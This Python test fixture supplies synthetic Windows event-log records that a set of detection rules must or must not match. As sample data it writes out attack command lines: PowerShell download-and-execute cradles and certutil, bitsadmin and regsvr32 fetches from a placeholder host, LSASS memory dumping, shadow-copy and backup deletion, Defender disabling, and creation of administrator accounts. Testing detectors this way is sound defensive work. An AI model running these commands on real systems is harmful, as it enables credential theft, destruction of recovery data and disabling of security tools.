"""Events that each single-event rule must and must not match."""

SYSMON = "Microsoft-Windows-Sysmon/Operational"
SYSTEM32 = "C:\\Windows\\System32\\"
RUNDLL32 = SYSTEM32 + "rundll32.exe"
DEFENDER = "Microsoft-Windows-Windows Defender/Operational"
DEFENDER_KEY = "SOFTWARE\\Microsoft\\Windows Defender"
DWORD_4 = "DWORD (0x00000004)"
POWERSHELL = SYSTEM32 + "WindowsPowerShell\\v1.0\\powershell.exe"
# UTF-16 base64 of: Write-Output 'hello world'
ENCODED = "VwByAGkAdABlAC0ATwB1AHQAcAB1AHQAIAAnAGgAZQBsAGwAbwAgAHcAbwByAGwAZAAnAA=="
RUN_KEY = "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run"

Case = tuple[str, int, dict[str, str]]


def process(image: str, commandline: str, parent: str = "C:\\parent.exe") -> Case:
    return SYSMON, 1, {"Image": image, "CommandLine": commandline, "ParentImage": parent}


def script(text: str) -> Case:
    return "Microsoft-Windows-PowerShell/Operational", 4104, {"ScriptBlockText": text}


def task(name: str, content: str) -> Case:
    return "Security", 4698, {"TaskName": name, "TaskContent": content}


def share(name: str, file: str, access_list: str) -> Case:
    data = {"ShareName": name, "RelativeTargetName": file, "AccessList": access_list}
    return "Security", 5145, data


def library(path: str, signed: str) -> Case:
    return SYSMON, 7, {"Image": "C:\\a.exe", "ImageLoaded": path, "Signed": signed}


def thread(source: str, target: str) -> Case:
    return SYSMON, 8, {"SourceImage": source, "TargetImage": target}


def access(source: str, target: str, granted: str) -> Case:
    data = {"SourceImage": source, "TargetImage": target, "GrantedAccess": granted}
    return SYSMON, 10, data


def registry(key: str, value: str = "C:\\Users\\Public\\a.exe", image: str = "C:\\a.exe") -> Case:
    return SYSMON, 13, {"TargetObject": key, "Details": value, "Image": image}


# Rule file name -> (events that must match, events that must not)
CASES: dict[str, tuple[list[Case], list[Case]]] = {
    "proc_creation_powershell_encoded": (
        [
            process(POWERSHELL, f"powershell.exe -NoP -enc {ENCODED}"),
            process(POWERSHELL, f"powershell -e {ENCODED}"),
            process(POWERSHELL, f"powershell /EncodedCommand {ENCODED}"),
            process(POWERSHELL, f'powershell -ec "{ENCODED}"'),
            process(POWERSHELL, "powershell -c [Convert]::FromBase64String('aGVsbG8=')"),
            (
                "Security",
                4688,
                {"NewProcessName": POWERSHELL, "CommandLine": f"powershell -enc {ENCODED}"},
            ),
            (
                SYSMON,
                1,
                {
                    "Image": "C:\\Temp\\renamed.exe",
                    "OriginalFileName": "PowerShell.EXE",
                    "CommandLine": f"renamed.exe -enc {ENCODED}",
                },
            ),
        ],
        [
            process(POWERSHELL, "powershell.exe -ExecutionPolicy Bypass -File C:\\setup.ps1"),
            process(POWERSHELL, "powershell.exe -Command Get-Content a -Encoding utf8"),
            process(POWERSHELL, "powershell -ep bypass -e short"),
            process("C:\\tools\\app.exe", f"app.exe -enc {ENCODED}"),
        ],
    ),
    "proc_access_lsass_memory": (
        [
            access("C:\\Temp\\tool.exe", SYSTEM32 + "lsass.exe", "0x1010"),
            access(SYSTEM32 + "rundll32.exe", SYSTEM32 + "lsass.exe", "0x1FFFFF"),
            access(SYSTEM32 + "Taskmgr.exe", SYSTEM32 + "lsass.exe", "0x1410"),
        ],
        [
            access(SYSTEM32 + "MRT.exe", SYSTEM32 + "lsass.exe", "0x1410"),
            access(SYSTEM32 + "svchost.exe", SYSTEM32 + "lsass.exe", "0x1000"),
            access(SYSTEM32 + "wininit.exe", SYSTEM32 + "lsass.exe", "0x1fffff"),
            access("C:\\Temp\\tool.exe", SYSTEM32 + "notepad.exe", "0x1fffff"),
        ],
    ),
    "proc_creation_schtasks_suspicious_create": (
        [
            process(
                SYSTEM32 + "schtasks.exe",
                'schtasks /Create /SC ONLOGON /TN upd /TR "C:\\Users\\Public\\a.exe"',
            ),
            process(
                SYSTEM32 + "schtasks.exe",
                'schtasks.exe /tn x /tr "powershell -w hidden -f a.ps1" /sc daily /create',
            ),
        ],
        [
            process(
                SYSTEM32 + "schtasks.exe",
                'schtasks /create /tn Backup /tr "C:\\Program Files\\Backup\\b.exe" /sc daily',
            ),
            process(SYSTEM32 + "schtasks.exe", "schtasks /query /tn C:\\Users\\Public\\a"),
            process(SYSTEM32 + "cmd.exe", "cmd /c echo /create powershell"),
        ],
    ),
    "registry_set_run_key": (
        [
            registry(RUN_KEY + "\\Updater"),
            registry("HKU\\S-1-5-21-1\\Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce\\x"),
            registry("HKLM\\SOFTWARE\\WOW6432Node\\Microsoft\\Windows\\CurrentVersion\\Run\\x"),
        ],
        [
            registry("HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Explorer\\x"),
            registry(RUN_KEY + "\\Updater", value="(Empty)"),
            (SYSMON, 12, {"TargetObject": RUN_KEY + "\\Updater", "EventType": "CreateKey"}),
        ],
    ),
    "win_event_log_cleared": (
        [
            ("Security", 1102, {}),
            ("System", 104, {"Channel": "Application"}),
        ],
        [
            ("Security", 4624, {}),
            ("Microsoft-Windows-TaskScheduler/Operational", 104, {}),
            ("Application", 1102, {}),
        ],
    ),
    "proc_creation_powershell_suspicious_arguments": (
        [
            process(POWERSHELL, "powershell (New-Object Net.WebClient).DownloadFile('a','b')"),
            process(POWERSHELL, "powershell -c iwr http://x.test/a | iex"),
            process(POWERSHELL, "powershell -nop -w hidden -file C:\\a.ps1"),
            process(POWERSHELL, "powershell -ExecutionPolicy Bypass -WindowStyle Hidden -f a.ps1"),
            process(POWERSHELL, "powershell -w 1 -ep bypass -f a.ps1"),
        ],
        [
            process(POWERSHELL, "powershell -WindowStyle Hidden -File C:\\Scripts\\backup.ps1"),
            process(POWERSHELL, "powershell -NoProfile -Command Get-Service"),
            process(POWERSHELL, "powershell Start-Process iexplore.exe"),
            process("C:\\tools\\app.exe", "app.exe Invoke-WebRequest"),
        ],
    ),
    "ps_script_suspicious_content": (
        [
            script("IEX $env:CACHE"),
            script("IEX (New-Object Net.WebClient).DownloadString('http://x.test/a')"),
            script(
                "& ([scriptblock]::Create([Text.Encoding]::UTF8.GetString("
                "[Convert]::FromBase64String($a))))"
            ),
            script("[System.Reflection.Assembly]::Load($bytes)"),
            script("$f = $k::VirtualAlloc(0, 4096, 0x3000, 0x40)"),
        ],
        [
            script("Write-Output $env:CACHE"),
            script("Invoke-WebRequest https://x.test/report.csv -OutFile report.csv"),
            script("[Convert]::FromBase64String($a) | Set-Content a.bin -Encoding Byte"),
            script("[System.Reflection.Assembly]::LoadWithPartialName('System.Web')"),
            ("Microsoft-Windows-PowerShell/Operational", 4103, {"ScriptBlockText": "iex iwr"}),
        ],
    ),
    "proc_creation_lsass_dump_tool": (
        [
            process("C:\\Temp\\p.exe", "p.exe -accepteula -ma lsass.exe out"),
            process("C:\\Temp\\procdump64.exe", "procdump64.exe lsass out"),
            process(SYSTEM32 + "rundll32.exe", "rundll32 comsvcs.dll, MiniDump 624 C:\\a.bin full"),
        ],
        [
            process("C:\\Temp\\procdump64.exe", "procdump64.exe -ma notepad.exe"),
            process(SYSTEM32 + "tasklist.exe", 'tasklist /fi "imagename eq lsass.exe"'),
            process(SYSTEM32 + "rundll32.exe", "rundll32 comsvcs.dll, Other"),
        ],
    ),
    "win_security_scheduled_task_suspicious": (
        [
            task("\\Updater", "<Command>C:\\Users\\Public\\a.exe</Command>"),
            task("\\x", "<Command>cmd</Command><Arguments>/c a.bat</Arguments>"),
        ],
        [
            task("\\Backup", "<Command>C:\\Program Files\\Backup\\b.exe</Command>"),
            task("\\Microsoft\\Windows\\Shell\\x", "<Command>rundll32.exe</Command>"),
            ("Security", 4699, {"TaskName": "\\x", "TaskContent": "powershell"}),
        ],
    ),
    "win_security_user_created": (
        [("Security", 4720, {"TargetUserName": "helper"})],
        [("Security", 4722, {"TargetUserName": "helper"}), ("System", 4720, {})],
    ),
    "proc_creation_net_user_add": (
        [
            process(SYSTEM32 + "net.exe", "net user helper Passw0rd /add"),
            # The order that Atomic Red Team uses, found in the live lab.
            process(SYSTEM32 + "net.exe", 'net  user /add "helper" "Passw0rd"'),
            process(SYSTEM32 + "net1.exe", "net1 user helper /ad", SYSTEM32 + "cmd.exe"),
        ],
        [
            ("Security", 4720, {"TargetUserName": "WDAGUtilityAccount"}),
            process(SYSTEM32 + "net1.exe", "net1 user helper /add", SYSTEM32 + "net.exe"),
            process(SYSTEM32 + "net.exe", "net user helper /delete"),
            process(SYSTEM32 + "net.exe", "net localgroup users helper /add"),
        ],
    ),
    "win_security_admin_group_member_added": (
        [
            ("Security", 4732, {"TargetSid": "S-1-5-32-544", "MemberSid": "S-1-5-21-1-2-3-1001"}),
            ("Security", 4728, {"TargetSid": "S-1-5-21-1-2-3-512"}),
            ("Security", 4756, {"TargetSid": "S-1-5-21-1-2-3-519"}),
        ],
        [
            ("Security", 4732, {"TargetSid": "S-1-5-32-545"}),
            ("Security", 4728, {"TargetSid": "S-1-5-21-1-2-3-513"}),
            ("Security", 4733, {"TargetSid": "S-1-5-32-544"}),
        ],
    ),
    "proc_creation_net_admin_group_add": (
        [
            process(SYSTEM32 + "net.exe", "net localgroup administrators helper /add"),
            process(SYSTEM32 + "net1.exe", 'net1 group "Domain Admins" helper /add /domain'),
        ],
        [
            process(SYSTEM32 + "net.exe", "net localgroup administrators"),
            process(SYSTEM32 + "net.exe", 'net localgroup "Remote Desktop Users" helper /add'),
            process(
                SYSTEM32 + "net1.exe",
                "net1 localgroup administrators helper /add",
                SYSTEM32 + "net.exe",
            ),
        ],
    ),
    "proc_creation_rundll32_suspicious": (
        [
            process(RUNDLL32, "rundll32.exe C:\\a.dll,#2"),
            process(RUNDLL32, "rundll32.exe javascript:alert(1)"),
            process(RUNDLL32, "rundll32 \\\\server\\share\\a.dll,Run"),
            process(RUNDLL32, "rundll32.exe C:\\Users\\a\\AppData\\Local\\a.dll,Run"),
            process(RUNDLL32, "rundll32 advpack.dll,LaunchINFSection a.inf,x,1,"),
            process(RUNDLL32, f'"{RUNDLL32}"'),
        ],
        [
            process(RUNDLL32, "rundll32 shell32.dll,OpenAs_RunDLL C:\\Users\\a\\Downloads\\a.x"),
            process(RUNDLL32, "rundll32.exe shell32.dll,Control_RunDLL desk.cpl"),
            process(RUNDLL32, "rundll32.exe \\\\?\\C:\\Windows\\System32\\a.dll,Run"),
            process(SYSTEM32 + "cmd.exe", "cmd /c echo javascript:"),
        ],
    ),
    "proc_creation_regsvr32_suspicious": (
        [
            process("C:\\a.exe", "a.exe /u /s /i:http://x.test/a b.dll"),
            process(SYSTEM32 + "regsvr32.exe", "regsvr32 /s /n /u /i:http://x.test/a scrobj.dll"),
            process(SYSTEM32 + "regsvr32.exe", "regsvr32 /s C:\\Users\\Public\\a.dll"),
        ],
        [
            process(SYSTEM32 + "regsvr32.exe", 'regsvr32 /s "C:\\Program Files\\App\\a.dll"'),
            process(SYSTEM32 + "notepad.exe", "notepad C:\\Temp\\a.sct"),
        ],
    ),
    "proc_creation_mshta_suspicious": (
        [
            process(SYSTEM32 + "mshta.exe", "mshta.exe -Embedding"),
            process(SYSTEM32 + "mshta.exe", "mshta http://x.test/a.hta"),
            process(SYSTEM32 + "mshta.exe", "mshta.exe C:\\Users\\a\\Downloads\\a.hta"),
            process(SYSTEM32 + "cmd.exe", "cmd /c whoami", SYSTEM32 + "mshta.exe"),
        ],
        [
            process(SYSTEM32 + "mshta.exe", 'mshta "C:\\Program Files\\App\\setup.hta"'),
            process(SYSTEM32 + "notepad.exe", "notepad", SYSTEM32 + "mshta.exe"),
        ],
    ),
    "proc_creation_recovery_inhibited": (
        [
            process(SYSTEM32 + "vssadmin.exe", "vssadmin.exe Delete Shadows /all /quiet"),
            process(SYSTEM32 + "vssadmin.exe", "vssadmin resize shadowstorage /for=c: /on=c:"),
            process(SYSTEM32 + "wbem\\WMIC.exe", "wmic shadowcopy delete"),
            process(SYSTEM32 + "wbadmin.exe", "wbadmin delete catalog -quiet"),
            process(SYSTEM32 + "bcdedit.exe", "bcdedit /set {default} recoveryenabled No"),
            process(POWERSHELL, "Get-WmiObject Win32_ShadowCopy | % { $_.Delete() }"),
        ],
        [
            process(SYSTEM32 + "vssadmin.exe", "vssadmin list shadows"),
            process(SYSTEM32 + "wbem\\WMIC.exe", "wmic shadowcopy list brief"),
            process(SYSTEM32 + "wbadmin.exe", "wbadmin get versions"),
            process(SYSTEM32 + "bcdedit.exe", "bcdedit /enum"),
        ],
    ),
    "proc_creation_lolbin_download": (
        [
            process("C:\\a.exe", "a.exe /lockscreenurl:https://x.test/a /eventName:b"),
            process(SYSTEM32 + "certutil.exe", "certutil -urlcache -split -f http://x.test/a a"),
            process(SYSTEM32 + "bitsadmin.exe", "bitsadmin /transfer j http://x.test/a C:\\a"),
        ],
        [
            process(SYSTEM32 + "certutil.exe", "certutil -hashfile a.iso SHA256"),
            process(SYSTEM32 + "certutil.exe", "certutil -urlcache * delete"),
            process(SYSTEM32 + "bitsadmin.exe", "bitsadmin /list /allusers"),
        ],
    ),
    "win_defender_protection_disabled": (
        [
            (DEFENDER, 5001, {}),
            (
                DEFENDER,
                5007,
                {"New Value": f"HKLM\\{DEFENDER_KEY}\\Exclusions\\Paths\\x = 0x0"},
            ),
        ],
        [
            (DEFENDER, 5007, {"New Value": f"HKLM\\{DEFENDER_KEY}\\Scan\\ScanOnlyIfIdle = 0x1"}),
            (DEFENDER, 5000, {}),
            ("Application", 5001, {}),
        ],
    ),
    "registry_set_defender_disabled": (
        [
            registry(
                "HKLM\\System\\CurrentControlSet\\Control\\WMI\\Autologger\\DefenderApiLogger\\Start",
                "DWORD (0x00000000)",
            ),
            registry(
                "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\\DisableAntiSpyware",
                "DWORD (0x00000001)",
            ),
            registry("HKLM\\System\\CurrentControlSet\\Services\\WinDefend\\Start", DWORD_4),
            registry(f"HKLM\\{DEFENDER_KEY}\\Exclusions\\Paths\\C:\\x", "DWORD (0x00000000)"),
        ],
        [
            registry(
                "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\\DisableAntiSpyware",
                "DWORD (0x00000000)",
            ),
            registry("HKLM\\System\\CurrentControlSet\\Services\\Spooler\\Start", DWORD_4),
        ],
    ),
    "proc_creation_defender_tampering": (
        [
            process(POWERSHELL, "Set-MpPreference -LowThreatDefaultAction 6"),
            process(POWERSHELL, "Set-MpPreference -DisableRealtimeMonitoring $true"),
            process(POWERSHELL, "Add-MpPreference -ExclusionPath C:\\x"),
            process("C:\\MpCmdRun.exe", '"C:\\MpCmdRun.exe" -RemoveDefinitions -All'),
            process(SYSTEM32 + "sc.exe", "sc.exe stop WinDefend"),
        ],
        [
            process(POWERSHELL, "Set-MpPreference -DisableRealtimeMonitoring $false"),
            process(POWERSHELL, "Get-MpPreference"),
            process("C:\\MpCmdRun.exe", "MpCmdRun.exe -SignatureUpdate"),
            process(SYSTEM32 + "sc.exe", "sc query WinDefend"),
        ],
    ),
    "proc_creation_wmic_process_create": (
        [process(SYSTEM32 + "wbem\\WMIC.exe", "wmic /node:HOST2 process call create calc.exe")],
        [
            process(SYSTEM32 + "wbem\\WMIC.exe", "wmic process list brief"),
            process(SYSTEM32 + "cmd.exe", "cmd /c echo process call create"),
        ],
    ),
    "proc_creation_wmiprvse_child": (
        [process(SYSTEM32 + "cmd.exe", "cmd /c whoami", SYSTEM32 + "wbem\\WmiPrvSE.exe")],
        [
            process(SYSTEM32 + "cmd.exe", "cmd", "C:\\Windows\\explorer.exe"),
            process("C:\\App\\agent.exe", "agent", SYSTEM32 + "wbem\\WmiPrvSE.exe"),
        ],
    ),
    "win_service_install_suspicious": (
        [
            ("System", 7045, {"ServiceName": "x", "ImagePath": "%COMSPEC% /c echo a > b"}),
            ("System", 7045, {"ServiceName": "x", "ImagePath": "%SystemRoot%\\qWhTbUvA.exe"}),
            ("System", 7045, {"ServiceName": "P", "ImagePath": "%SystemRoot%\\PSEXESVC.exe"}),
            ("Security", 4697, {"ServiceFileName": "\\\\127.0.0.1\\ADMIN$\\a.exe"}),
        ],
        [
            ("System", 7045, {"ServiceName": "x", "ImagePath": '"C:\\Program Files\\A\\a.exe"'}),
            ("System", 7036, {"ServiceName": "x", "ImagePath": "cmd.exe"}),
            ("Application", 7045, {"ImagePath": "cmd.exe"}),
        ],
    ),
    "win_security_admin_share_write": (
        [
            share("\\\\*\\ADMIN$", "a.exe", "%%1541 %%4417"),
            share("\\\\*\\C$", "Windows\\Temp\\a.dll", "WriteData (or AddFile)"),
        ],
        [
            share("\\\\*\\ADMIN$", "a.exe", "%%1541 %%4416"),
            share("\\\\*\\ADMIN$", "a.txt", "%%4417"),
            share("\\\\*\\Public", "a.exe", "%%4417"),
        ],
    ),
    "proc_creation_net_use_admin_share": (
        [
            process(SYSTEM32 + "net.exe", "net use \\\\HOST2\\ADMIN$ /user:a b"),
            process(SYSTEM32 + "net.exe", "net use Z: \\\\10.0.0.2\\c$"),
        ],
        [
            process(SYSTEM32 + "net.exe", "net use Z: \\\\server\\share"),
            process(SYSTEM32 + "net.exe", "net view \\\\HOST2\\ADMIN$"),
        ],
    ),
    "proc_creation_office_child_shell": (
        [process(SYSTEM32 + "cmd.exe", "cmd /c a", "C:\\Program Files\\Office16\\WINWORD.EXE")],
        [
            process("C:\\App\\viewer.exe", "viewer", "C:\\Program Files\\Office16\\WINWORD.EXE"),
            process("C:\\Program Files\\Office16\\WINWORD.EXE", "winword", SYSTEM32 + "cmd.exe"),
        ],
    ),
    "proc_creation_system_parent_shell": (
        [
            process(SYSTEM32 + "cmd.exe", "cmd", SYSTEM32 + "services.exe"),
            process(POWERSHELL, "powershell", SYSTEM32 + "inetsrv\\w3wp.exe"),
            process(SYSTEM32 + "cmd.exe", "cmd", "C:\\Apache\\bin\\tomcat9.exe"),
        ],
        [
            process(SYSTEM32 + "svchost.exe", "svchost -k x", SYSTEM32 + "services.exe"),
            process(SYSTEM32 + "cmd.exe", "cmd", "C:\\Windows\\explorer.exe"),
        ],
    ),
    "create_remote_thread_suspicious_source": (
        [
            thread(POWERSHELL, SYSTEM32 + "notepad.exe"),
            thread("C:\\Users\\a\\AppData\\Local\\a.exe", "C:\\Windows\\explorer.exe"),
        ],
        [
            thread(SYSTEM32 + "csrss.exe", SYSTEM32 + "notepad.exe"),
            thread("C:\\Program Files\\App\\a.exe", "C:\\Program Files\\App\\b.exe"),
        ],
    ),
    "proc_creation_user_folder": (
        [process("C:\\Users\\a\\AppData\\Local\\Temp\\a.exe", "a.exe")],
        [
            process("C:\\Program Files\\App\\a.exe", "a.exe C:\\Users\\a\\AppData\\x"),
            process(SYSTEM32 + "cmd.exe", "cmd", "C:\\Users\\Public\\a.exe"),
        ],
    ),
    "file_event_program_in_user_folder": (
        [(SYSMON, 11, {"TargetFilename": "C:\\Users\\a\\Downloads\\setup.EXE"})],
        [
            (SYSMON, 11, {"TargetFilename": "C:\\Users\\a\\Downloads\\report.pdf"}),
            (SYSMON, 11, {"TargetFilename": "C:\\Program Files\\App\\a.exe"}),
            (SYSMON, 11, {"TargetFilename": "C:\\x\\Temp\\__PSScriptPolicyTest_ab.c1.ps1"}),
            (SYSMON, 23, {"TargetFilename": "C:\\Users\\a\\Downloads\\setup.exe"}),
        ],
    ),
    "win_service_installed": (
        [
            ("System", 7045, {"ServiceName": "x", "ImagePath": "C:\\Program Files\\A\\a.exe"}),
            ("Security", 4697, {"ServiceFileName": "C:\\Program Files\\A\\a.exe"}),
        ],
        [("System", 7036, {"param1": "x"}), ("Application", 7045, {})],
    ),
    "win_scheduled_task_registered": (
        [
            task("\\Backup", "<Command>C:\\Program Files\\Backup\\b.exe</Command>"),
            ("Microsoft-Windows-TaskScheduler/Operational", 106, {"TaskName": "\\Backup"}),
        ],
        [
            task("\\Microsoft\\Windows\\Defrag\\x", "<Command>defrag.exe</Command>"),
            ("Microsoft-Windows-TaskScheduler/Operational", 200, {"TaskName": "\\Backup"}),
        ],
    ),
    "create_remote_thread_any": (
        [thread("C:\\Program Files\\App\\a.exe", SYSTEM32 + "notepad.exe")],
        [
            (SYSMON, 10, {"SourceImage": "C:\\a.exe", "TargetImage": "C:\\b.exe"}),
            thread("<unknown process>", SYSTEM32 + "notepad.exe"),
        ],
    ),
    "image_load_unsigned_user_folder": (
        [library("C:\\Users\\a\\AppData\\Local\\a.dll", "false")],
        [
            library("C:\\Users\\a\\AppData\\Local\\a.dll", "true"),
            library("C:\\Program Files\\App\\a.dll", "false"),
        ],
    ),
    "proc_creation_powershell_policy_bypass": (
        [
            process(POWERSHELL, "powershell.exe -ExecutionPolicy Bypass -File C:\\setup.ps1"),
            process(POWERSHELL, "powershell -NoProfile -Command Get-Service"),
        ],
        [
            process(POWERSHELL, "powershell.exe -File C:\\setup.ps1"),
            process("C:\\tools\\app.exe", "app.exe -nop"),
        ],
    ),
    "proc_creation_wmiprvse_any_child": (
        [process("C:\\App\\agent.exe", "agent", SYSTEM32 + "wbem\\WmiPrvSE.exe")],
        [
            process(SYSTEM32 + "wbem\\WMIADAP.exe", "wmiadap", SYSTEM32 + "wbem\\WmiPrvSE.exe"),
            process("C:\\App\\agent.exe", "agent", SYSTEM32 + "services.exe"),
        ],
    ),
    "registry_set_com_object_user": (
        [registry("HKU\\S-1-5-21-1_Classes\\CLSID\\{1}\\InprocServer32\\(Default)")],
        [
            registry("HKLM\\SOFTWARE\\Classes\\CLSID\\{1}\\InprocServer32\\(Default)"),
            registry("HKU\\S-1-5-21-1_Classes\\CLSID\\{1}\\ProgID\\(Default)"),
        ],
    ),
    "win_service_disabled": (
        [("System", 7040, {"param1": "Backup", "param2": "auto start", "param3": "disabled"})],
        [
            ("System", 7040, {"param1": "Backup", "param2": "disabled", "param3": "auto start"}),
            ("Application", 7040, {"param3": "disabled"}),
        ],
    ),
}
